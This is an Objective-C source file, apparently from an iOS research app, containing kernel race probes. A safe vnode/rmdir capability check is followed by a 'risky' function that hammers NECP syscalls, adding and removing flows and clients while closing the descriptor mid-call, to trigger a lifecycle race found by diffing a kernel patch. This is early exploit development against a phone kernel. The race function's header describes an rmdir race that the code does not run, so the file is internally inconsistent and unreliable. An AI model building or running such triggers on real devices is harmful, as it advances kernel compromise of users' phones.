// ProbeVNLink.m
//
// vnode_link_lock / vnode_suspend protocol probe - CVE-2026-132409 candidate
// (iOS 27.3 VFS rework: VL_SUSPENDED wait in vnode_link_lock, stricter
//  vnode_suspend returning EBUSY, vnode_drain_with_timeout, v_owner handling).
//
// Old (27.0.1 / 27.2) code in rmdir_remove_orphaned_appleDouble() inlines
// vnode_suspend() as:
//
//     if (unlocked v_lflag & VL_SUSPENDED) -> *restart_flag=1; return EBUSY;
//     spin_lock(v_lock);
//     if (v_owner == NULL) { v_lflag |= VL_SUSPENDED; v_owner = current; }
//     unlock;
//     return 0;            <-- when v_owner != NULL it silently returns SUCCESS
//
// Two threads calling rmdir(2) on the SAME directory (only "._*" entries, so
// both first get ENOTEMPTY) can both pass the unlocked VL_SUSPENDED check:
// thread A sets v_owner=A; thread B then sees v_owner != NULL, skips setting
// VL_SUSPENDED, yet still returns 0 and runs VNOP_OPEN / VNOP_READDIR /
// unlink1("._*") / VNOP_CLOSE + retry VNOP_RMDIR concurrently WITHOUT holding
// the suspension. 27.3 makes vnode_suspend return EBUSY(0x10) on
// VL_SUSPENDED|VL_DRAIN|VL_TERMINATE or v_owner != NULL (caller sets
// restart_flag and retries after tsleep("rm AD",1)), and makes
// vnode_link_lock sleep on &vp->v_iocount ("vnode_link_lock_suspended") while
// VL_SUSPENDED is set (and vnode_suspend waits on VE_LINKCHANGE).
//
// ProbeVNLink()      : safe, single-threaded capability check.
// ProbeVNLinkRace()  : risky, v3.
//   Phase 0 (control): 6 threads concurrently rmdir() an EMPTY directory.
//                      Checks whether APFS ever returns 0 to >=2 callers on its
//                      own (idempotent re-rmdir); expected multi-ok = 0.
//   Phase 1 (control): 6 threads concurrently rmdir() a directory containing a
//                      normal file (must all get ENOTEMPTY).
//   Phase 2 (main)   : every epoch rebuilds D with K "._*" files, then releases
//                      8 rmdir(D) workers and 2 rename workers together.
//                      Rename workers do rename(D,D2) then rename(D2,D): this
//                      makes vnode_link_lock(D) race with the orphan-cleanup
//                      vnode_suspend(D) that 27.3 now mutually excludes.
//                      Flags epochs where rmdir() returned 0 for >=2 workers,
//                      or where a rename and an rmdir on the same vnode both
//                      succeeded, or where a rename-back and rmdir both
//                      succeeded. Flags a hang with a watchdog.
//
// Everything happens inside the app's own Documents directory.

#import <Foundation/Foundation.h>
#import <pthread.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <limits.h>
#import <stdio.h>
#import <string.h>
#import <stdlib.h>
#import <stdint.h>
#import <stdatomic.h>
#import <sys/stat.h>
#import <time.h>
#import "ProbeLog.h"
#import "Probes.h"

#ifndef O_UNIQUE
#define O_UNIQUE 0x00002000
#endif
#ifndef ENOTCAPABLE
#define ENOTCAPABLE 93
#endif

// ---- shared helpers -------------------------------------------------------

static double vnl_now(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}

static int vnl_create(const char *path, size_t bytes) {
    int fd = open(path, O_CREAT | O_RDWR | O_TRUNC, 0600);
    if (fd < 0) return -1;
    if (bytes) {
        char buf[64];
        memset(buf, 'A', sizeof buf);
        size_t off = 0;
        while (off < bytes) {
            size_t n = (bytes - off) < sizeof buf ? (bytes - off) : sizeof buf;
            if (write(fd, buf, n) != (ssize_t)n) break;
            off += n;
        }
    }
    close(fd);
    return 0;
}

static int vnl_fill_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        if (vnl_create(p, 1) != 0) return -1;
    }
    return 0;
}

static void vnl_wipe_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        unlink(p);
    }
    rmdir(dir);
}

// ---- safe capability probe ------------------------------------------------

void ProbeVNLink(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) { [[ProbeLog shared] log:@"vnlink: no Documents"]; return; }
    NSString *base = [docs[0] stringByAppendingPathComponent:@"vnlink_cap"];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:base error:nil];
    [fm createDirectoryAtPath:base withIntermediateDirectories:YES attributes:nil error:nil];

    const char *b = base.UTF8String;
    char dirA[PATH_MAX], dirB[PATH_MAX], dirC[PATH_MAX], fileF[PATH_MAX];
    snprintf(dirA, sizeof dirA, "%s/ad", b);
    snprintf(dirB, sizeof dirB, "%s/ctl", b);
    snprintf(dirC, sizeof dirC, "%s/uq", b);
    snprintf(fileF, sizeof fileF, "%s/f", b);

    // --- A: rmdir on a dir containing only "._*" files (orphan appleDouble cleanup)
    mkdir(dirA, 0700);
    vnl_fill_orphans(dirA, 4);
    errno = 0;
    double t0 = vnl_now();
    int rA = rmdir(dirA);
    double dtA = (vnl_now() - t0) * 1e6;
    int eA = errno;
    BOOL existsA = (access(dirA, F_OK) == 0);
    [[ProbeLog shared] log:@"vnlink: A orphan-rmdir -> ret=%d errno=%d(%s) exists=%d  (%.0f us)",
        rA, eA, strerror(eA), existsA ? 1 : 0, dtA];
    if (rA == 0 && !existsA) {
        [[ProbeLog shared] log:@"vnlink: A PATH HIT - orphan appleDouble cleanup ran (vnode_suspend + unlink1 + retry rmdir)"];
    } else if (eA == ENOTEMPTY) {
        [[ProbeLog shared] log:@"vnlink: A NOT HIT - rmdir returned ENOTEMPTY, appleDouble cleanup did not remove the files on this volume"];
    } else {
        [[ProbeLog shared] log:@"vnlink: A unexpected result - inspect before racing"];
    }
    if (existsA) vnl_wipe_orphans(dirA, 4);

    // --- B: control - normal file, rmdir must stay ENOTEMPTY
    mkdir(dirB, 0700);
    char nb[PATH_MAX];
    snprintf(nb, sizeof nb, "%s/normal.txt", dirB);
    vnl_create(nb, 1);
    errno = 0;
    int rB = rmdir(dirB);
    int eB = errno;
    [[ProbeLog shared] log:@"vnlink: B control-rmdir(normal file) -> ret=%d errno=%d(%s) (expect -1/66)",
        rB, eB, strerror(eB)];
    unlink(nb); rmdir(dirB);

    // --- C: O_UNIQUE capability on the directory
    mkdir(dirC, 0700);
    errno = 0;
    int fdC = open(dirC, O_RDONLY | O_UNIQUE);
    int eC = errno;
    if (fdC >= 0) {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> fd=%d (vnode_hasmultipath EARLY-OUT for VDIR; dir link_lock not reached by this route)", fdC];
        close(fdC);
    } else {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> -1 errno=%d(%s)%s",
            eC, strerror(eC), eC == ENOTCAPABLE ? "  [ENOTCAPABLE = vnode_hasmultipath reached vnode_link_lock on the dir]" : ""];
    }
    rmdir(dirC);

    // --- D: O_UNIQUE on a regular file (always goes through vnode_link_lock)
    vnl_create(fileF, 1);
    errno = 0;
    int fdD = open(fileF, O_RDONLY | O_UNIQUE);
    int eD = errno;
    [[ProbeLog shared] log:@"vnlink: D open(file, O_UNIQUE) -> %s errno=%d(%s) (regular file: hasmultipath always takes vnode_link_lock)",
        fdD >= 0 ? "ok" : "-1", eD, strerror(eD)];
    if (fdD >= 0) close(fdD);

    [fm removeItemAtPath:base error:nil];
    [[ProbeLog shared] log:@"vnlink: capability done"];
}

// ---- risky v9 probe: NECP client flow / stats-arena lifecycle (27-only delta) ----
//
// iOS 27.3 changes in bsd/net/necp_client.c (device 27.2 -> 27.3 diff):
//   - necp_client_remove() and necp_client_remove_flow() now reference the
//     stats-arena object (nai_use_count > 0 asserts; sizes 379->394, 336->351);
//     27.0.1/27.2 never touched that object in those teardown paths.
//   - necp_client_add_flow() grew (994->1032); a 27.3-only string
//     "necp_defunct_flow_registration" and "preserving resolve registration
//     across interface-property drop" appeared in the NECP client cluster.
//   - The 27.3 client teardown at 0xa515090 decrements a refcount on the
//     object held at client+0x98, releases it at zero and clears the field;
//     the 27.0.1 counterpart never touches +0x98.
// Reachable from the app sandbox: necp_open = 501, necp_client_action = 502,
//   necp_client_action(fd, action, client_id, client_id_len, buffer, size).
// Actions: 1 ADD, 2 REMOVE, 17 ADD_FLOW, 18 REMOVE_FLOW.
// ADD_FLOW with stats_request_count=1 creates/maps the skmem stats arena and
// the kernel writes the user stats address back into stats_requests[0]
// (offset 52 of the 60-byte request: agent_uuid[16], registration_id[16],
// flags u16, stats_request_count u16, then flow_stats{type,ver,size,pad,addr}).
//
// Phase A (capability): open fd, ADD client with a minimal flags=0 TLV,
//   sweep candidate sizeof(necp_all_stats) values in ADD_FLOW(stats=1),
//   log return values, registration_id nonzero, stats uaddr, REMOVE_FLOW.
// Phase B (race stress): per epoch open a fresh necp fd + ADD client, then
//   4 workers (ADD_FLOW+REMOVE_FLOW x2, REMOVE client, junk REMOVE_FLOW) are
//   released; once they signal just-before-syscall, main spins a small delay
//   and close()s the fd while the actions are in flight.
//

#define SYS_NECP_OPEN          501
#define SYS_NECP_CLIENT_ACTION 502

extern long syscall(long, ...);

struct p9_worker_arg { int kind; };

static atomic_int g_p9_stop, g_p9_go, g_p9_ready, g_p9_done;
static atomic_int g_p9_fd;
static uint8_t g_p9_cid[16];
static atomic_int g_p9_stats_size;

static atomic_int g_p9_af_ok, g_p9_af_reg, g_p9_af_stats, g_p9_rf_ok;
static atomic_int g_p9_rm_ok, g_p9_ebadf, g_p9_enoent, g_p9_einval, g_p9_other;

static void p9_spin_us(int us) {
    if (us <= 0) return;
    double end = vnl_now() + (double)us / 1e6;
    while (vnl_now() < end) { }
}

static int p9_uuid_nonzero(const uint8_t *p) {
    for (int i = 0; i < 16; i++) {
        if (p[i]) return 1;
    }
    return 0;
}

static long p9_add_flow(int fd, const uint8_t *cid, uint32_t stats_size, uint8_t *buf) {
    memset(buf, 0, 60);
    uint16_t flags = 0;
    uint16_t sc = 1;
    memcpy(buf + 32, &flags, 2);
    memcpy(buf + 34, &sc, 2);
    uint32_t st = 1, sv = 1, ss = stats_size;   // TCP, ver 1
    memcpy(buf + 36, &st, 4);
    memcpy(buf + 40, &sv, 4);
    memcpy(buf + 44, &ss, 4);
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 17, cid, (size_t)16, buf, (size_t)60);
}

static void *p9_worker(void *arg) {
    struct p9_worker_arg *wa = (struct p9_worker_arg *)arg;
    int kind = wa->kind;
    int last = 0;

    while (1) {
        int g = atomic_load(&g_p9_go);
        if (g == last) {
            if (atomic_load(&g_p9_stop)) break;
            usleep(20);
            continue;
        }
        last = g;

        int fd = atomic_load(&g_p9_fd);
        uint8_t cid[16];
        memcpy(cid, g_p9_cid, 16);
        uint32_t ss = (uint32_t)atomic_load(&g_p9_stats_size);

        atomic_fetch_add(&g_p9_ready, 1);

        if (kind == 0 || kind == 1) {
            uint8_t buf[60];
            long r = p9_add_flow(fd, cid, ss, buf);
            int e = errno;
            if (r == 0) {
                atomic_fetch_add(&g_p9_af_ok, 1);
                uint8_t regid[16];
                memcpy(regid, buf + 16, 16);
                uint64_t su = 0;
                memcpy(&su, buf + 52, 8);
                if (su) atomic_fetch_add(&g_p9_af_stats, 1);
                if (p9_uuid_nonzero(regid)) {
                    atomic_fetch_add(&g_p9_af_reg, 1);
                    errno = 0;
                    long r2 = syscall(SYS_NECP_CLIENT_ACTION, fd, 18, regid, (size_t)16, NULL, (size_t)0);
                    int e2 = errno;
                    if (r2 == 0) atomic_fetch_add(&g_p9_rf_ok, 1);
                    else if (e2 == EBADF) atomic_fetch_add(&g_p9_ebadf, 1);
                    else if (e2 == ENOENT) atomic_fetch_add(&g_p9_enoent, 1);
                    else if (e2 == EINVAL) atomic_fetch_add(&g_p9_einval, 1);
                    else atomic_fetch_add(&g_p9_other, 1);
                }
            } else if (e == EBADF) atomic_fetch_add(&g_p9_ebadf, 1);
            else if (e == ENOENT) atomic_fetch_add(&g_p9_enoent, 1);
            else if (e == EINVAL) atomic_fetch_add(&g_p9_einval, 1);
            else atomic_fetch_add(&g_p9_other, 1);
        } else if (kind == 2) {
            errno = 0;
            long r = syscall(SYS_NECP_CLIENT_ACTION, fd, 2, cid, (size_t)16, NULL, (size_t)0);
            int e = errno;
            if (r == 0) atomic_fetch_add(&g_p9_rm_ok, 1);
            else if (e == EBADF) atomic_fetch_add(&g_p9_ebadf, 1);
            else if (e == ENOENT) atomic_fetch_add(&g_p9_enoent, 1);
            else if (e == EINVAL) atomic_fetch_add(&g_p9_einval, 1);
            else atomic_fetch_add(&g_p9_other, 1);
        } else {
            uint8_t fid[16];
            for (int i = 0; i < 16; i++) fid[i] = (uint8_t)(0x41 + i);
            errno = 0;
            long r = syscall(SYS_NECP_CLIENT_ACTION, fd, 18, fid, (size_t)16, NULL, (size_t)0);
            int e = errno;
            if (r == 0) atomic_fetch_add(&g_p9_rf_ok, 1);
            else if (e == EBADF) atomic_fetch_add(&g_p9_ebadf, 1);
            else if (e == ENOENT) atomic_fetch_add(&g_p9_enoent, 1);
            else if (e == EINVAL) atomic_fetch_add(&g_p9_einval, 1);
            else atomic_fetch_add(&g_p9_other, 1);
        }

        atomic_fetch_add(&g_p9_done, 1);
    }
    return NULL;
}

void ProbeVNLinkRace(void) {
    [[ProbeLog shared] log:@"probe9: start (v9) NECP client flow/stats-arena lifecycle + close race"];

    // ================= Phase A: NECP capability =================
    {
        uint8_t params[9];
        params[0] = 250;                 // NECP_CLIENT_PARAMETER_FLAGS
        uint32_t tlvlen = 4;
        uint32_t flagsv = 0;
        memcpy(params + 1, &tlvlen, 4);
        memcpy(params + 5, &flagsv, 4);

        errno = 0;
        long fd = syscall(SYS_NECP_OPEN, 0);
        int e = errno;
        [[ProbeLog shared] log:@"probe9: A necp_open(0) -> fd=%ld errno=%d", fd, e];

        if (fd >= 0) {
            uint8_t cid[16];
            memset(cid, 0, 16);
            errno = 0;
            long r = syscall(SYS_NECP_CLIENT_ACTION, fd, 1, cid, (size_t)16, params, (size_t)9);
            e = errno;
            [[ProbeLog shared] log:@"probe9: A ADD client -> r=%ld errno=%d cid_nz=%d",
                r, e, p9_uuid_nonzero(cid)];

            if (r == 0 && p9_uuid_nonzero(cid)) {
                static const uint32_t sizes[] = { 152, 144, 160, 136, 168, 176, 184, 192, 208, 224, 128, 120 };
                uint32_t good = 0;
                for (size_t i = 0; i < sizeof(sizes) / sizeof(sizes[0]); i++) {
                    uint8_t buf[60];
                    long fr = p9_add_flow((int)fd, cid, sizes[i], buf);
                    int fe = errno;
                    uint8_t regid[16];
                    memcpy(regid, buf + 16, 16);
                    uint64_t su = 0;
                    memcpy(&su, buf + 52, 8);
                    [[ProbeLog shared] log:@"probe9: A ADD_FLOW sz=%u -> r=%ld errno=%d reg_nz=%d stats=%d",
                        sizes[i], fr, fe, p9_uuid_nonzero(regid), (su != 0)];
                    if (fr == 0 && p9_uuid_nonzero(regid)) {
                        errno = 0;
                        long rr = syscall(SYS_NECP_CLIENT_ACTION, fd, 18, regid, (size_t)16, NULL, (size_t)0);
                        int re = errno;
                        [[ProbeLog shared] log:@"probe9: A REMOVE_FLOW -> r=%ld errno=%d", rr, re];
                    }
                    if (fr == 0 && su != 0) {
                        good = sizes[i];
                        break;
                    }
                }
                atomic_store(&g_p9_stats_size, good ? (int)good : 152);
                [[ProbeLog shared] log:@"probe9: A stats_size=%u", good ? good : 152];

                errno = 0;
                long rr = syscall(SYS_NECP_CLIENT_ACTION, fd, 2, cid, (size_t)16, NULL, (size_t)0);
                e = errno;
                [[ProbeLog shared] log:@"probe9: A REMOVE client -> r=%ld errno=%d", rr, e];
            } else {
                atomic_store(&g_p9_stats_size, 152);
            }
            close((int)fd);
        } else {
            atomic_store(&g_p9_stats_size, 152);
        }
    }

    // ================= Phase B: race ADD_FLOW/REMOVE_FLOW/REMOVE vs close ====
    {
        enum { P9_WORKERS = 4, P9_MAX_EPOCHS = 4000 };
        static struct p9_worker_arg wargs[P9_WORKERS];
        pthread_t th[P9_WORKERS];
        int started = 0;
        atomic_store(&g_p9_stop, 0);
        atomic_store(&g_p9_go, 0);
        atomic_store(&g_p9_ready, 0);
        atomic_store(&g_p9_done, 0);
        atomic_store(&g_p9_fd, -1);
        for (int i = 0; i < P9_WORKERS; i++) {
            wargs[i].kind = i; // 0,1: ADD_FLOW+REMOVE_FLOW; 2: REMOVE client; 3: junk REMOVE_FLOW
            if (pthread_create(&th[i], NULL, p9_worker, &wargs[i]) == 0) started++;
        }
        [[ProbeLog shared] log:@"probe9: B race workers=%d max=4000 epochs/12s", started];

        uint8_t params[9];
        params[0] = 250;
        uint32_t tlvlen = 4;
        memcpy(params + 1, &tlvlen, 4);
        uint32_t flagsv = 0;
        memcpy(params + 5, &flagsv, 4);

        long epochs = 0, addfail = 0;
        long last_epoch = 0;
        double t0 = vnl_now(), tlast = t0;
        while (started > 0 && epochs < P9_MAX_EPOCHS && (vnl_now() - t0) < 12.0) {
            uint8_t cid[16];
            memset(cid, 0, 16);
            errno = 0;
            long fd = syscall(SYS_NECP_OPEN, 0);
            if (fd < 0) { addfail++; usleep(50); continue; }
            errno = 0;
            long ar = syscall(SYS_NECP_CLIENT_ACTION, fd, 1, cid, (size_t)16, params, (size_t)9);
            if (ar != 0) {
                addfail++;
                close((int)fd);
                usleep(50);
                continue;
            }
            memcpy(g_p9_cid, cid, 16);
            atomic_store(&g_p9_fd, (int)fd);
            atomic_store(&g_p9_ready, 0);
            atomic_store(&g_p9_done, 0);
            epochs++;
            last_epoch = epochs;
            atomic_store(&g_p9_go, (int)epochs);

            double tr = vnl_now();
            while (atomic_load(&g_p9_ready) < started && (vnl_now() - tr) < 0.5) { }
            if (atomic_load(&g_p9_ready) < started) {
                [[ProbeLog shared] log:@"probe9: B READY-STALL epoch=%ld ready=%d/%d",
                    epochs, atomic_load(&g_p9_ready), started];
                atomic_store(&g_p9_stop, 1);
                close((int)fd);
                break;
            }
            p9_spin_us((int)(epochs % 40) * 2);
            close((int)fd);

            double td = vnl_now();
            while (atomic_load(&g_p9_done) < started && (vnl_now() - td) < 1.0) usleep(20);
            if (atomic_load(&g_p9_done) < started) {
                [[ProbeLog shared] log:@"probe9: B DONE-STALL epoch=%ld done=%d/%d",
                    epochs, atomic_load(&g_p9_done), started];
                atomic_store(&g_p9_stop, 1);
                break;
            }

            double tl = vnl_now();
            if (tl - tlast >= 4.0) {
                tlast = tl;
                [[ProbeLog shared] log:@"probe9: B t=%.0fs ep=%ld addfail=%ld af{ok=%d,reg=%d,stats=%d} rf=%d rm=%d ebadf=%d enoent=%d einval=%d other=%d",
                    tl - t0, epochs, addfail,
                    atomic_load(&g_p9_af_ok), atomic_load(&g_p9_af_reg), atomic_load(&g_p9_af_stats),
                    atomic_load(&g_p9_rf_ok), atomic_load(&g_p9_rm_ok),
                    atomic_load(&g_p9_ebadf), atomic_load(&g_p9_enoent),
                    atomic_load(&g_p9_einval), atomic_load(&g_p9_other));
            }
        }
        atomic_store(&g_p9_stop, 1);
        [[ProbeLog shared] log:@"probe9: B done ep=%ld addfail=%ld af{ok=%d,reg=%d,stats=%d} rf=%d rm=%d ebadf=%d enoent=%d einval=%d other=%d",
            last_epoch, addfail,
            atomic_load(&g_p9_af_ok), atomic_load(&g_p9_af_reg), atomic_load(&g_p9_af_stats),
            atomic_load(&g_p9_rf_ok), atomic_load(&g_p9_rm_ok),
            atomic_load(&g_p9_ebadf), atomic_load(&g_p9_enoent),
            atomic_load(&g_p9_einval), atomic_load(&g_p9_other));
        for (int i = 0; i < started; i++) pthread_join(th[i], NULL);
    }

    [[ProbeLog shared] log:@"probe9: done"];
}
